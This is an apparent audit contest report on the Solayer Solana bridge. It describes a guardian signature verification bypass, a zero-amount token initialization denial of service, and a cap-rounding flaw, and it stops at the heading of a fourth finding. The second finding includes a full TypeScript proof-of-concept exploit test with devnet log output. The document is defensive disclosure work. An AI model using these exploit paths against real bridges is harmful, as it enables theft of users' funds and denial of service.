# Solayer-bridge Audit Report

> By Kris RenZo

## About Solayer
The Solayer Bridge (sBridge) is a canonical, SVM-native cross-chain bridge specifically designed to securely transfer assets and execute cross-chain transactions between Solana and Solayer environments. Unlike generic multichain bridges, sBridge is tightly aligned with the Solana Virtual Machine (SVM) execution semantics, enhancing interoperability, performance, and security.


This was an [audit contest](https://cantina.xyz/code/0f543452-2076-438f-86ae-bbd6b065fffb/overview) hosted by Cantina

**Findings (my findings / total findings)**

- H: 2/3
- M: 3/6 (M-04 excluded)



## \[H-01\] Lack of Access Control in Signature Verification Leads to False Verification and Theft

## Executive Summary

A critical security vulnerability exists in the `verify_signature` instruction that allows any attacker to bypass guardian signature verification and falsely validate transactions. This vulnerability stems from the absence of access control mechanisms and reliance on user-controlled data for cryptographic verification.

### Vulnerability Details

#### Root Cause

The `verify_signature` instruction lacks proper access control, allowing any account to invoke it. Additionally, the verification logic relies entirely on user-controlled instruction data rather than performing actual cryptographic signature validation.

#### Technical Analysis

##### 1\. Missing Access Control

The `VerifySignature` struct only dubs the signer as `operator` without any validation that this signer is the authorized operator to perform signature verification:

```rust
#[derive(Accounts)]
pub struct VerifySignature<'info> {
    #[account(mut)]
    operator: Signer<'info>,  // No authorization checks
    // ... other accounts
}
```

##### 2\. Ineffective Validation Logic

The verification process in `verify_signature` performs only basic checks that can be easily bypassed:

```rust
    pub fn verify_signature(
        &mut self,
        bump: VerifySignatureBumps,
        msg_hash: [u8; 32],
        signer_indexes: Vec<u8>,
    ) -> Result<()> {
        // @audit Validates the signer count is within valid bounds (1 to total guardian count)
        // This is easy to pass as attacker only needs to provide the correct number of items in signer_indexes
        require!(
            !signer_indexes.is_empty()
                && signer_indexes.len() <= self.guardian_info.guardians.len(),
            BridgeHandlerError::InvalidSignerCount
        );

        // @audit Checks that none of the provided signer indexes already exist in verified signatures
        // Easy to pass -- attacker passes pass the right indexes Or pass every index at once
        require!(
            !signer_indexes
                .iter()
                .any(|index| self.verified_signatures.pubkey_index.contains(index)),
            BridgeHandlerError::GuardianSignatureAlreadyExists
        );

        // make sure there is no duplicate signer indexes
        let mut unique_signer_indexes = signer_indexes.clone();
        unique_signer_indexes.sort();
        unique_signer_indexes.dedup();
        // @audit Compares the length of the deduplicated vector with the original
        // Easy to pass -- attacker avoids passing in duplicate items
        require!(
            unique_signer_indexes.len() == signer_indexes.len(),
            BridgeHandlerError::InvalidSignerIndexes
        );

        let concat_sig_count = self.verified_signatures.pubkey_index.len() + signer_indexes.len();
        // @audit Calculates total signatures (existing + new) and validates against limits
        // Easy to pass -- it's easy for attacker to achieve the right number
        require!(
            concat_sig_count <= self.guardian_info.guardians.len()
                && concat_sig_count <= MAX_GUARDIAN_SIGNATURES,
            BridgeHandlerError::InvalidGuardianSigCount
        );
```

##### 3\. Cryptographic Verification Bypass

The `verify_ed25519_ix` function relies on instruction introspection to verify signatures, but this approach is fundamentally flawed without access control:

> See Transaction Introspection section below

```rust
    pub fn verify_ed25519_ix(
        ix_sysvar_account: &AccountInfo,
        signers: Vec<Pubkey>,
        message: [u8; MESSAGE_DATA_SIZE],
    ) -> Result<()> {
        // @audit the returned data here is set by the program invoking this instruction.
        // And because it can be any program due to lack of access control users can set it how they please
        let ed25519_inst = get_instruction_relative(-1, ix_sysvar_account)?;
        // @audit Check that program ID matches Solana's built-in Ed25519 program
        // this is a standard check to make sure the ix_sysvar_account account is correct -- Doesn't stop the attack
        require!(
            ed25519_program::check_id(&ed25519_inst.program_id),
            BridgeHandlerError::InvalidEd25519ProgramId
        );
        // @audit Verify that Ed25519 program instruction doesn't reference any accounts
        // Easy pass as data is controlled by user
        require!(
            ed25519_inst.accounts.is_empty(),
            BridgeHandlerError::InvalidEd25519Accounts
        );
        // @audit Check that instruction data is at least 2 bytes (header + at least one offset struct)
        // Easy pass as data is controlled by user
        require!(
            ed25519_inst.data.len() > 1,
            BridgeHandlerError::InvalidEd25519Data
        );

        let signatures = load_signatures(&ed25519_inst.data)?;

        // Easy pass as its merely an equality check
        require!(
            signatures.len() == signers.len(),
            BridgeHandlerError::InvalidGuardianSigCount
        );
        
        for (id, sig_bundle) in signatures.iter().enumerate() {
        require!(
            // @audit-lead both sides of the equation is set by the attacker
            // attacker just needs to make sure the order of signers and signatures matches
            sig_bundle.pubkey == signers[id].to_bytes(),
            BridgeHandlerError::InvalidGuardianSignaturePubKey
        );
        require!(
            // @audit-lead both sides of the equation is set by the attacker
            sig_bundle.msg == message,
            BridgeHandlerError::InvalidGuardianSignatureMessage
        );
        // @audit even worse, sig_bundle.signature is not validated
    }
```

#### Transaction Introspection (`get_instruction_relative`)

The `get_instruction_relative` function in Solana’s `solana_program::sysvar::instructions` module retrieves an `Instruction` from the same transaction, relative to the current instruction’s position. This enables programs to inspect, verify, or interact with other instructions.

**Signature:**

```rust
pub fn get_instruction_relative(
    index_relative_to_current: i64,
    instruction_sysvar_account_info: &AccountInfo<'_>,
) -> Result<Instruction, ProgramError>
```

**Parameters:**

- `index_relative_to_current`: Offset from the current instruction (`0` = current, `-1` = previous, `1` = next). *(`verify_ed25519_ix` uses -1)*
- `instruction_sysvar_account_info`: The `instructions` sysvar account, provided by the caller.  
    **Return:**  
    `Ok(Instruction)` if found, or `Err(ProgramError)` (e.g., `UnsupportedSysvar` if the account is invalid).  
    **Usage:**  
    Lets programs access and parse other instructions in a transaction—crucial when one instruction’s behavior depends on another. *(like in `verify_ed25519_ix`)*

**References**

- https://solana.stackexchange.com/questions/2447/is-there-any-way-to-tell-if-a-program-was-invoked-via-cpi-in-a-transaction
- https://docs.rs/solana-program-ed25519-dalek-bump/latest/solana_program_ed25519_dalek_bump/sysvar/instructions/fn.get_instruction_relative.html
- https://docs.rs/solana-program-ed25519-dalek-bump/latest/src/solana_program_ed25519_dalek_bump/sysvar/instructions.rs.html#271-295
- https://solana.com/docs/core/transactions

#### Attack Vector

1.  **Arbitrary Invocation**: Any attacker can call `verify_signature` with any `operator` account
2.  **Data Manipulation**: The attacker controls the instruction data that gets validated
3.  **Bypass Verification**: Since validation compares user-provided data against itself, the attacker can craft data that passes all checks without actual guardian signatures

### Impact

This vulnerability has severe implications for the bridge's security model:

1.  **Denial of Service (DoS)**: Attackers can populate the `verified_signatures` account with fake signatures, preventing legitimate guardian verification attempts.
2.  **Fund Theft**: processing fabricated `verified_signature` leads to illegal token creation and theft.
3.  **Trust Model Compromise**: The entire guardian-based security model becomes ineffective as anyone can verify a transaction even before the actual verification by guardians.

### Recommendation

**Implement Access Control:** Add proper authorization checks to ensure only authorized entities can call `verify_signature`. This also verifies that the transaction originates from the expected guardian network rather than arbitrary callers.

## \[H-02\] Missing Minimum Bridge Amount Validation Allows DoS Attack on Token Initialization Leading to Stuck Assets

### Summary

The `bridge_asset_source_chain` function lacks minimum bridge amount validation for non-SOL tokens, allowing attackers to initialize `TokenInfo` accounts with incorrect native token flags using zero amounts. This prevents operators from properly setting up wrapped tokens via `add_token` and causes legitimate bridging operations to fail due to insufficient vault balances.

### Vulnerability Details

The vulnerability exists in the `bridge_asset_source_chain` function where token information is initialized when it doesn't exist. The code assumes that if `TokenInfo` is not initialized, the token must be native to the current chain:

```rust
if !self.token_info.is_solana_native_token && !self.token_info.is_solayer_native_token {
    // token info not exists before, then it is a native token on current chain
    if chain == Chain::Solana {
        self.token_info.is_solana_native_token = true;
        self.token_info.is_solayer_native_token = false;
    } else {
        self.token_info.is_solana_native_token = false;
        self.token_info.is_solayer_native_token = true;
    }
}
```

Considering mint addresses are deterministic, an attacker can pretend to bridge an unregistered Wrapped Token to get it registered as a native token, and a target native mint as a non-native token.  
Because there's no minimum amount validation for the `amount` parameter, only for `additional_sol_gas` (when greater than zero). This allows attackers to initialize token info with zero amounts, incorrectly marking wrapped tokens as native tokens.

### Attack Path

1.  Attacker identifies a wrapped token mint address (e.g., wrapped USDC on Solana)
2.  Attacker calls `bridge_asset_source_chain` with:
    - The wrapped token's mint address
    - `amount = 0` (no minimum enforced)
    - Any valid `target_mint` and `recipient`
3.  The function creates a new `TokenInfo` account and incorrectly sets native token flags
4.  When operators try to call `add_token` for the same mint, the function sees `is_token_already_exists = true` and skips initialization
5.  Legitimate users attempting to bridge the original token versions fail because the bridge expects the vault to have sufficient balance for a "native" token

## Proof of Concept
- Add to tests/tokenInfoIssue.ts
- Test with `anchor test --skip-build tests/tokenInfoIssue.ts`
- Change (increase) `init_nonce` value before running test to avoid the test failing to the program attempting to reinitialize existing account.

<details><summary>Code</summary>

```ts
import * as anchor from "@coral-xyz/anchor";
import {
  clusterApiUrl,
  Connection,
  LAMPORTS_PER_SOL,
  PublicKey,
  SystemProgram,
  SYSVAR_RENT_PUBKEY,
  Keypair,
} from "@solana/web3.js";
import {
  loadKeypairFromFile,
  log,
  newTransactionWithComputeUnitPriceAndLimit,
} from "./utils";
import BridgeHandlerProgramIDL from "../target/idl/bridge_program.json";
import {
  BRIDGE_HANDLER_SOLANA_NONCE,
  BRIDGE_PROGRAM_ID,
  METADATA_PROGRAM_ID,
} from "./constants";
import {
  ASSOCIATED_TOKEN_PROGRAM_ID,
  getAssociatedTokenAddressSync,
  TOKEN_PROGRAM_ID,
  createInitializeMint2Instruction,
  createMint,
  getOrCreateAssociatedTokenAccount,
  createMintToInstruction,
  createAssociatedTokenAccountInstruction,
  MINT_SIZE,
} from "@solana/spl-token";

const SOLANA_MANAGER = loadKeypairFromFile("./keys/devnet/solana_manager.json");
const SOLANA_OPERATOR = loadKeypairFromFile("./keys/devnet/solana_operator.json");
const FEE_VAULT = loadKeypairFromFile("./keys/devnet/fee_vault.json");

describe("Missing Minimum Bridge Amount Validation - DoS Attack on Token Initialization", () => {
  console.log(`signer wallet public key is: ${SOLANA_MANAGER.publicKey}`);
  
  // Create a connection with the official Solana devnet RPC for better reliability
  const connection = new Connection("https://api.devnet.solana.com", "confirmed");
  const provider = new anchor.AnchorProvider(
    connection,
    new anchor.Wallet(SOLANA_MANAGER),
    { commitment: "confirmed" }
  );
  anchor.setProvider(provider);

  const program = new anchor.Program(
    BridgeHandlerProgramIDL as anchor.Idl,
    BRIDGE_PROGRAM_ID,
    provider
  );

  let bridgeHandler: PublicKey;
  let guardianInfo: PublicKey;
  let testMint: Keypair;
  let bridgeMint: PublicKey;
  let bridgeHandlerVault: PublicKey;
  let tokenInfo: PublicKey;
  let metadata: PublicKey;
  let attackerMint: Keypair; // Attacker's mint for the attack
  let attackerVault: PublicKey; // Attacker's token vault

  before(async () => {
    // Generate test mints for testing
    testMint = Keypair.generate();
    attackerMint = Keypair.generate(); // This will be used to demonstrate the attack
    
    // Generate a random nonce to avoid conflicts with already initialized bridge handlers
    const init_nonce = new anchor.BN(1356);

    [bridgeHandler] = PublicKey.findProgramAddressSync(
      [Buffer.from("bridge_handler"), init_nonce.toArrayLike(Buffer, "be", 8)],
      program.programId
    );

    [guardianInfo] = PublicKey.findProgramAddressSync(
      [Buffer.from("guardian_info"), bridgeHandler.toBuffer()],
      program.programId
    );

    // Calculate the bridge mint PDA - this is the mint that will be created by the bridge
    [bridgeMint] = PublicKey.findProgramAddressSync(
      [
        Buffer.from("mint"),
        bridgeHandler.toBuffer(),
        testMint.publicKey.toBuffer(), // sourceMint
      ],
      program.programId
    );

    // Calculate tokenInfo and metadata using bridgeMint
    [tokenInfo] = PublicKey.findProgramAddressSync(
      [Buffer.from("token_info"), bridgeHandler.toBuffer(), bridgeMint.toBuffer()],
      program.programId
    );

    [metadata] = PublicKey.findProgramAddressSync(
      [Buffer.from("metadata"), METADATA_PROGRAM_ID.toBuffer(), bridgeMint.toBuffer()],
      METADATA_PROGRAM_ID
    );
    
    bridgeHandlerVault = getAssociatedTokenAddressSync(
      bridgeMint,
      bridgeHandler,
      true
    );

    // Calculate attacker's token info account
    attackerVault = getAssociatedTokenAddressSync(
      attackerMint.publicKey,
      SOLANA_MANAGER.publicKey,
      false
    );
    
    // Log addresses for debugging
    console.log(`bridge handler: ${bridgeHandler.toString()}`);
    console.log(`guardian info: ${guardianInfo.toString()}`);
    console.log(`test mint (sourceMint): ${testMint.publicKey.toString()}`);
    console.log(`attacker mint: ${attackerMint.publicKey.toString()}`);
    console.log(`bridge mint: ${bridgeMint.toString()}`);
    console.log(`bridge handler vault: ${bridgeHandlerVault.toString()}`);
    console.log(`token info: ${tokenInfo.toString()}`);
    console.log(`metadata: ${metadata.toString()}`);
    console.log(`attacker vault: ${attackerVault.toString()}`);

    // Check balance and airdrop SOL if needed
    const balance = await provider.connection.getBalance(SOLANA_MANAGER.publicKey);
    console.log(`SOLANA_MANAGER balance: ${balance / LAMPORTS_PER_SOL} SOL`);
    
    if (balance < 2 * LAMPORTS_PER_SOL) {
      console.log("Airdropping 2 SOL to SOLANA_MANAGER...");
      try {
        const airdropSignature = await provider.connection.requestAirdrop(
          SOLANA_MANAGER.publicKey,
          2 * LAMPORTS_PER_SOL
        );
        await provider.connection.confirmTransaction(airdropSignature, "confirmed");
        console.log("Airdrop successful");
      } catch (error) {
        console.error("Airdrop failed:", error);
        throw error;
      }
    }

    // Initialize the bridge program
    console.log("\n Initializing the bridge program...");
    console.log(
      `signer wallet balance is: ${
        (await provider.connection.getBalance(SOLANA_MANAGER.publicKey)) / LAMPORTS_PER_SOL
      } SOL`
    );

    let tx = newTransactionWithComputeUnitPriceAndLimit();
    
    const initInst = await program.methods
      .initialize(init_nonce, 1) // 1 for Solana
      .accounts({
        signer: SOLANA_MANAGER.publicKey,
        bridgeHandler,
        guardianInfo,
        feeVault: FEE_VAULT.publicKey,
        manager: SOLANA_MANAGER.publicKey,
        operator: SOLANA_OPERATOR.publicKey,
        systemProgram: SystemProgram.programId,
      })
      .instruction();

    tx.add(initInst);

    try {
      const signature = await provider.connection.sendTransaction(tx, [SOLANA_MANAGER], {
        skipPreflight: true,
      });
      await log(signature);
      
      console.log("Waiting for transaction confirmation...");
      const confirmation = await provider.connection.confirmTransaction(signature, "confirmed");
      
      if (confirmation.value.err) {
        throw new Error(`Transaction failed: ${JSON.stringify(confirmation.value.err)}`);
      }
      
      console.log("Program initialized successfully");
    } catch (error) {
      console.error("Failed to initialize program:", error);
      throw error;
    }

    // Create and mint some tokens to the attacker's vault for the attack
    console.log("\n Creating attacker mint and vault...");
    
    try {
      // Create the attacker's mint
      const createMintTx = newTransactionWithComputeUnitPriceAndLimit();
      
      // First, create the mint account
      const createAccountInst = SystemProgram.createAccount({
        fromPubkey: SOLANA_MANAGER.publicKey,
        newAccountPubkey: attackerMint.publicKey,
        space: MINT_SIZE, // MINT_SIZE from SPL token
        lamports: await provider.connection.getMinimumBalanceForRentExemption(MINT_SIZE),
        programId: TOKEN_PROGRAM_ID,
      });
      createMintTx.add(createAccountInst);
      
      // Then initialize the mint
      const createMintInst = createInitializeMint2Instruction(
        attackerMint.publicKey, // mint
        9, // decimals
        SOLANA_MANAGER.publicKey, // mint authority
        SOLANA_MANAGER.publicKey, // freeze authority
        TOKEN_PROGRAM_ID // token program ID
      );
      createMintTx.add(createMintInst);
      
      const createMintSig = await provider.connection.sendTransaction(createMintTx, [SOLANA_MANAGER, attackerMint], {
        skipPreflight: true,
      });
      await log(createMintSig);
      await provider.connection.confirmTransaction(createMintSig, "confirmed");
      console.log("Attacker mint created successfully");

      // Create attacker's token vault
      const createVaultTx = newTransactionWithComputeUnitPriceAndLimit();
      const createVaultInst = createAssociatedTokenAccountInstruction(
        SOLANA_MANAGER.publicKey, // payer
        attackerVault, // associated token
        SOLANA_MANAGER.publicKey, // owner
        attackerMint.publicKey // mint
      );
      createVaultTx.add(createVaultInst);
      
      const createVaultSig = await provider.connection.sendTransaction(createVaultTx, [SOLANA_MANAGER], {
        skipPreflight: true,
      });
      await log(createVaultSig);
      await provider.connection.confirmTransaction(createVaultSig, "confirmed");
      console.log("Attacker vault created successfully");

      // Mint some tokens to the attacker's vault
      const mintToTx = newTransactionWithComputeUnitPriceAndLimit();
      const mintToInst = createMintToInstruction(
        attackerMint.publicKey, // mint
        attackerVault, // to
        SOLANA_MANAGER.publicKey, // authority
        1000000000 // amount (1 token with 9 decimals)
      );
      mintToTx.add(mintToInst);
      
      const mintToSig = await provider.connection.sendTransaction(mintToTx, [SOLANA_MANAGER], {
        skipPreflight: true,
      });
      await log(mintToSig);
      await provider.connection.confirmTransaction(mintToSig, "confirmed");
      console.log(" Tokens minted to attacker vault successfully");
      
    } catch (error) {
      console.error(" Failed to create attacker mint/vault:", error);
      throw error;
    }
  });

  it("should demonstrate DoS attack via zero amount bridge_asset_source_chain call", async () => {
    console.log("\n Starting DoS attack demonstration...");
    
    // Step 1: Attacker calls bridge_asset_source_chain with zero amount
    // This will initialize TokenInfo with incorrect native token flags
    console.log("\n Step 1: Attacker calls bridge_asset_source_chain with zero amount");
    
    const bridgeProofNonce = new anchor.BN(Math.random() * 100_000_000);
    const [bridgeProof] = PublicKey.findProgramAddressSync(
      [
        Buffer.from("bridge_proof"),
        bridgeHandler.toBuffer(),
        SOLANA_MANAGER.publicKey.toBuffer(),
        bridgeProofNonce.toArrayLike(Buffer, "be", 8),
      ],
      program.programId
    );

    // Calculate token info for the attacker's mint
    const [attackerTokenInfo] = PublicKey.findProgramAddressSync(
      [Buffer.from("token_info"), bridgeHandler.toBuffer(), attackerMint.publicKey.toBuffer()],
      program.programId
    );

    // Calculate bridge mint for attacker's mint
    const [attackerBridgeMint] = PublicKey.findProgramAddressSync(
      [
        Buffer.from("mint"),
        bridgeHandler.toBuffer(),
        attackerMint.publicKey.toBuffer(),
      ],
      program.programId
    );

    // Calculate bridge handler vault for attacker's mint
    const attackerBridgeHandlerVault = getAssociatedTokenAddressSync(
      attackerMint.publicKey,
      bridgeHandler,
      true
    );

    console.log(`Attacker token info: ${attackerTokenInfo.toString()}`);
    console.log(`Attacker bridge mint: ${attackerBridgeMint.toString()}`);
    console.log(`Attacker bridge handler vault: ${attackerBridgeHandlerVault.toString()}`);

    try {
      let tx = newTransactionWithComputeUnitPriceAndLimit();
      
      // This is the key vulnerability: calling with amount = 0 and additional_sol_gas = 0
      const bridgeAssetSourceChainInst = await program.methods
        .bridgeAssetSourceChain(
          bridgeProofNonce,
          new anchor.BN(0), // VULNERABILITY: amount = 0 (no minimum enforced for non-SOL tokens)
          SOLANA_MANAGER.publicKey, // recipient
          attackerMint.publicKey, // target_mint (using the same mint for simplicity)
          new anchor.BN(0) // additional_sol_gas = 0 (no minimum enforced when zero)
        )
        .accounts({
          signer: SOLANA_MANAGER.publicKey,
          mint: attackerMint.publicKey, // Using attacker's mint
          signerVault: attackerVault,
          bridgeHandler,
          bridgeHandlerVault: attackerBridgeHandlerVault,
          bridgeProof,
          tokenInfo: attackerTokenInfo,
          feeVault: FEE_VAULT.publicKey,
          tokenProgram: TOKEN_PROGRAM_ID,
          associatedTokenProgram: ASSOCIATED_TOKEN_PROGRAM_ID,
          systemProgram: SystemProgram.programId,
        })
        .instruction();

      tx.add(bridgeAssetSourceChainInst);

      console.log("Executing bridge_asset_source_chain with amount = 0...");
      const signature = await provider.connection.sendTransaction(tx, [SOLANA_MANAGER], {
        skipPreflight: true,
      });
      await log(signature);
      
      console.log("Waiting for transaction confirmation...");
      const confirmation = await provider.connection.confirmTransaction(signature, "confirmed");
      
      if (confirmation.value.err) {
        throw new Error(`Transaction failed: ${JSON.stringify(confirmation.value.err)}`);
      }
      
      console.log("VULNERABILITY EXPLOITED: bridge_asset_source_chain succeeded with amount = 0");
      console.log("TokenInfo account initialized with incorrect native token flags");
      
    } catch (error) {
      console.error("bridge_asset_source_chain failed:", error);
      throw error;
    }

    // Step 2: Verify that TokenInfo was incorrectly initialized
    console.log("\n📋 Step 2: Verifying incorrect TokenInfo initialization");
    
    try {
      const tokenInfoAccount = await program.account.tokenInfo.fetch(attackerTokenInfo);
      console.log("TokenInfo account data:");
      console.log(`  - solana_mint: ${(tokenInfoAccount as any).solanaMint.toString()}`);
      console.log(`  - solayer_mint: ${(tokenInfoAccount as any).solayerMint.toString()}`);
      console.log(`  - is_solana_native_token: ${(tokenInfoAccount as any).isSolanaNativeToken}`);
      console.log(`  - is_solayer_native_token: ${(tokenInfoAccount as any).isSolayerNativeToken}`);
      console.log(`  - pause: ${(tokenInfoAccount as any).pause}`);
      
      // The vulnerability: the attacker's mint is now incorrectly marked as a native token
      if ((tokenInfoAccount as any).isSolanaNativeToken) {
        console.log("VULNERABILITY CONFIRMED: Attacker's mint incorrectly marked as Solana native token");
      } else {
        console.log("Unexpected: Attacker's mint not marked as native token");
      }
      
    } catch (error) {
      console.error("Failed to fetch TokenInfo account:", error);
      throw error;
    }

    // Step 3: Attempt to call add_token with the same mint - should fail/revert
    console.log("\n Step 3: Attempting to call add_token with the same mint");
    
    try {
      let tx = newTransactionWithComputeUnitPriceAndLimit();
      
      const addTokenInst = await program.methods
        .addToken(9, null, null, null) // decimal = 9, no metadata
        .accounts({
          operator: SOLANA_OPERATOR.publicKey,
          bridgeHandler,
          mint: attackerMint.publicKey,
          sourceMint: testMint.publicKey,
          bridgeHandlerVault: attackerBridgeHandlerVault,
          metadata,
          tokenInfo: attackerTokenInfo,
          tokenMetadataProgram: METADATA_PROGRAM_ID,
          associatedTokenProgram: ASSOCIATED_TOKEN_PROGRAM_ID,
          tokenProgram: TOKEN_PROGRAM_ID,
          systemProgram: SystemProgram.programId,
          rent: SYSVAR_RENT_PUBKEY,
        })
        .instruction();

      tx.add(addTokenInst);

      console.log("Attempting to call add_token with the same mint...");
      const signature = await provider.connection.sendTransaction(tx, [SOLANA_OPERATOR], {
        skipPreflight: true,
      });
      await log(signature);
      
      console.log("Waiting for transaction confirmation...");
      const confirmation = await provider.connection.confirmTransaction(signature, "confirmed");
      
      if (confirmation.value.err) {
        console.log("EXPECTED: add_token failed as expected due to incorrect TokenInfo flags");
        console.log(`Error: ${JSON.stringify(confirmation.value.err)}`);
      } else {
        console.log(" UNEXPECTED: add_token succeeded when it should have failed");
      }
      
    } catch (error) {
      console.log("EXPECTED: add_token failed as expected due to incorrect TokenInfo flags");
      console.log(`Error: ${error}`);
    }

  });
});

/**
 Log:
  Missing Minimum Bridge Amount Validation - DoS Attack on Token Initialization
  bridge handler: 2TmRjJB4pcjDHjjU2L791cwGoRGDukfv8qeXzZJHW42H
  guardian info: CzKZHfpX1qB3tAEW3tby4cvNzWVdsfDGj5hgkTpN7ymn
  test mint (sourceMint): BHAHv48FasWBEaD1CPiQkZJnS4s4jrAmV6iML8WE146V
  attacker mint: EG5JJzqMB8UVSXiY7uyfSgQh6YZH15XzSBAbfpDF6jQS
  bridge mint: f4sVdjMkqZtCcii22jhw39E7TaLjv2KdsRG361kuNU1
  bridge handler vault: 6kgbZhtcMzHDbW7L583SRaRUQeAYEsMow6BEzGt69FKu
  token info: 55dYyoEHmDpeeyjfeaQkGgeS8jXv2Bs1VT7kkGViuNGQ
  metadata: 9uSG863JsMXeSgHHvQJt1FFX45aFHYGJiQSs2rFJFNys
  attacker vault: 8e9PUvg52Ls5SQfqzK7q7dYE1EabSm3xYpoWKHmPRfYo
  SOLANA_MANAGER balance: 7.77447536 SOL

   Initializing the bridge program...
  signer wallet balance is: 7.77447536 SOL
  Your transaction details:
          - https://explorer.solana.com/tx/45f5bJikhaL237vYDDsjv8QuRAY3xqT8d8tbFqtRVNrdSbiJ4YtdTzU9KSNuyS3jkMXHUXJxTGQxbUr8bvNZYUTf?cluster=devnet
          - https://solana.fm/tx/45f5bJikhaL237vYDDsjv8QuRAY3xqT8d8tbFqtRVNrdSbiJ4YtdTzU9KSNuyS3jkMXHUXJxTGQxbUr8bvNZYUTf?cluster=devnet
   Waiting for transaction confirmation...
   Program initialized successfully

   Creating attacker mint and vault...
  Your transaction details:
          - https://explorer.solana.com/tx/36dsPLhbtPi2UtDB4nfLdH6gEYTSuuK3XgeyeBEXaqEfJFT3Fdc198dY2LnqSmCr9fYEdzesshWeqbDqd1rXREc2?cluster=devnet
          - https://solana.fm/tx/36dsPLhbtPi2UtDB4nfLdH6gEYTSuuK3XgeyeBEXaqEfJFT3Fdc198dY2LnqSmCr9fYEdzesshWeqbDqd1rXREc2?cluster=devnet
   Attacker mint created successfully
  Your transaction details:
          - https://explorer.solana.com/tx/3Nxv3PQt3RAY2ZT7qmhhnMLCohHYLJrXqpxfHMkGgUfY6vwXGLE3eFHVpHab3zs1utGa5NBk54pY4xSA2egzviwE?cluster=devnet
          - https://solana.fm/tx/3Nxv3PQt3RAY2ZT7qmhhnMLCohHYLJrXqpxfHMkGgUfY6vwXGLE3eFHVpHab3zs1utGa5NBk54pY4xSA2egzviwE?cluster=devnet
   Attacker vault created successfully
  Your transaction details:
          - https://explorer.solana.com/tx/37CCtSmsYAogZmYDWjHnpU2y2oXPqYtKGJtn843bpTdiPK8DyMguaB2gi6piGSW53XRuAD44qqcRXrpL4qByNf1o?cluster=devnet
          - https://solana.fm/tx/37CCtSmsYAogZmYDWjHnpU2y2oXPqYtKGJtn843bpTdiPK8DyMguaB2gi6piGSW53XRuAD44qqcRXrpL4qByNf1o?cluster=devnet
   Tokens minted to attacker vault successfully

   Starting DoS attack demonstration...

   Step 1: Attacker calls bridge_asset_source_chain with zero amount
  Attacker token info: GDeaDSf3fUusnjTWatW9RusGYTAgYcUPaUV5nZo4JvHd
  Attacker bridge mint: 2dmQhVAFqRqahuZKu33ug3dyjTnfXN83h1F7wJdzSQfA
  Attacker bridge handler vault: CtmG1S99r6XavK9uqx5Rtet5CunQ9iFPwjUirYiSJQYP
   Executing bridge_asset_source_chain with amount = 0...
  Your transaction details:
          - https://explorer.solana.com/tx/2p2Gp79BKpDkkEmGRz3SxAae7rSTztteLVRZrC1yfhKLqs5n6LdwK9zAaQdzxrLLCyea3u7sJsYG9k743mSwoetT?cluster=devnet
          - https://solana.fm/tx/2p2Gp79BKpDkkEmGRz3SxAae7rSTztteLVRZrC1yfhKLqs5n6LdwK9zAaQdzxrLLCyea3u7sJsYG9k743mSwoetT?cluster=devnet
   Waiting for transaction confirmation...
   VULNERABILITY EXPLOITED: bridge_asset_source_chain succeeded with amount = 0
   TokenInfo account initialized with incorrect native token flags

   Step 2: Verifying incorrect TokenInfo initialization
   TokenInfo account data:
    - solana_mint: EG5JJzqMB8UVSXiY7uyfSgQh6YZH15XzSBAbfpDF6jQS
    - solayer_mint: EG5JJzqMB8UVSXiY7uyfSgQh6YZH15XzSBAbfpDF6jQS
    - is_solana_native_token: true
    - is_solayer_native_token: false
    - pause: false
   VULNERABILITY CONFIRMED: Attacker's mint incorrectly marked as Solana native token

  Step 3: Attempting to call add_token with the same mint
  Attempting to call add_token with the same mint...
  Your transaction details:
          - https://explorer.solana.com/tx/2SRj2nn2hTj5Ev5agLHRNwk1Y9qjRmEkHTa9zea9EX2qKA1bMjkbuZk97km9Ctt51rV2mZrvC3Tewy8E6rLBzoeC?cluster=devnet
          - https://solana.fm/tx/2SRj2nn2hTj5Ev5agLHRNwk1Y9qjRmEkHTa9zea9EX2qKA1bMjkbuZk97km9Ctt51rV2mZrvC3Tewy8E6rLBzoeC?cluster=devnet
   Waiting for transaction confirmation...
  EXPECTED: add_token failed as expected due to incorrect TokenInfo flags
  Error: {"InstructionError":[2,{"Custom":2006}]}
      ✔ should demonstrate DoS attack via zero amount bridge_asset_source_chain call (3010ms)


    1 passing (10s)
 */

```

</details>

### Impact Details

This vulnerability allows attackers to permanently prevent proper initialization of wrapped tokens, causing the `add_token` function to be ineffective for affected tokens. Users attempting to bridge the original versions of these tokens will have their deposits stuck because the bridge handler vault lacks the expected balance for tokens incorrectly marked as native.

Imapact: High - medium (breaks core functionality - DoS)  
Likelidhood: High (can be triggered by any user, without significant constraints)  
Severity: High

### Recommendations

Implement minimum bridge amount validation for all tokens, not just SOL:

```diff
    pub fn bridge_asset_source_chain(
        ...
    ) -> Result<u64> {
        self.init_if_needed_and_check_bridge_handler_vault()?;
+   	require!(amount >= MIN_BRIDGE_AMOUNT, BridgeHandlerError::AmountTooSmall);

        // ...
    }
```

## \[M-01\] Incorrect Token Amount Rounding in Bridge Cap Validation Causes False Transaction Rejections

### Summary

The bridge system rounds up token amounts to 1.0 when calculating dollar values for instant bridge cap validation, causing legitimate bridge transactions to be falsely rejected even when the cap limit has not been reached. This affects all whitelisted tokens, with higher-priced tokens experiencing more frequent rejections.

### Vulnerability Details

The vulnerability exists in the `get_whitelisted_token_price` function in `programs/bridge/src/constants.rs` at lines 42-50. When calculating the dollar value of a token amount for bridge cap validation, the function rounds up any amount less than 1.0 token to exactly 1.0:

```rust
pub fn get_whitelisted_token_price(mint_address: Pubkey, amount: u64, decimals: u8) -> Option<f64> {
    let mut amount_with_decimal = amount as f64 / 10f64.powi(decimals as i32);
    if amount_with_decimal < 1.0 {
        amount_with_decimal = 1.0; // Incorrect rounding
    }
    SOLANA_WHITELISTED_TOKENS
        .iter()
        .find(|(mint, _)| *mint == mint_address)
        .map(|(_, price)| *price * amount_with_decimal as f64)
}
```

This rounded dollar value is then used in the bridge cap validation logic in `bridge_asset_target_chain.rs` at lines 109-125, where it compares against `instant_bridge_cap_remained_dollar`. The comparison uses the inflated dollar value instead of the actual token value, leading to false rejections when the real dollar value would be within the cap limit.

### Impact Details

The vulnerability causes legitimate bridge transactions to be rejected when users attempt to bridge token amounts that result in less than 1.0 token after decimal conversion, even when the actual dollar value is well within the instant bridge cap. Higher-priced tokens are disproportionately affected, as the rounding error represents a larger dollar value discrepancy.

### Recommendations

Consider the following approach instead:

1.  Remove the rounding logic from `get_whitelisted_token_price` and use the actual calculated amount for cap validation
2.  Implement proper dust prevention at the transaction level rather than inflating dollar calculations
3.  Add minimum amount validation before the during source bridging to prevent dust transactions without affecting cap enforcement

## \[M-02\] Missing `mut` Constraint on Writable Account Prevents On-Chain Updates in Anchor Program

### Summary

